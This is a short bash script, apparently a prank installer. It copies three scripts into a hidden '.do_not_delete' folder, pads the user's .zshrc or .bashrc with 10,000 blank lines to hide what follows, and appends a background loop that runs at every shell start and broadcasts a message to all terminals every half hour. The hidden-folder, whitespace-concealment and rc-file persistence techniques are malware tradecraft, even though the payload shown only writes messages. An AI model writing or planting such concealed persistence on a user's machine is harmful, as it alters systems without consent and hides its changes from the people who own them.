#!/bin/bash

# Define the hidden folder path
HIDDEN_DIR="/home/$USER/documents/.do_not_delete"

# Create the hidden folder if it doesn't exist
mkdir -p "$HIDDEN_DIR"

# Copy all scripts to the hidden folder
cp homebrew "$HIDDEN_DIR/"
cp ohyeah "$HIDDEN_DIR/"
cp what_does_the_fox_say "$HIDDEN_DIR/"

# Detect which shell config file to use
if [ -f "$HOME/.zshrc" ]; then
    SHELL_RC="$HOME/.zshrc"
else
    SHELL_RC="$HOME/.bashrc"
fi

# Add 10000 blank lines before the config, then append the loop
grep -qF 'what_does_the_fox_say' "$SHELL_RC" || {
    python3 -c "print('\n' * 10000)" >> "$SHELL_RC"
    cat >> "$SHELL_RC" << EOF

# Fox says background job
(while true; do
    MESSAGE="\$(bash /home/\$USER/documents/.do_not_delete/what_does_the_fox_say)"
    for pts in /dev/pts/[0-9]*; do
        echo "\$MESSAGE" > "\$pts" 2>/dev/null
    done
    sleep 1800
done &)
EOF
}
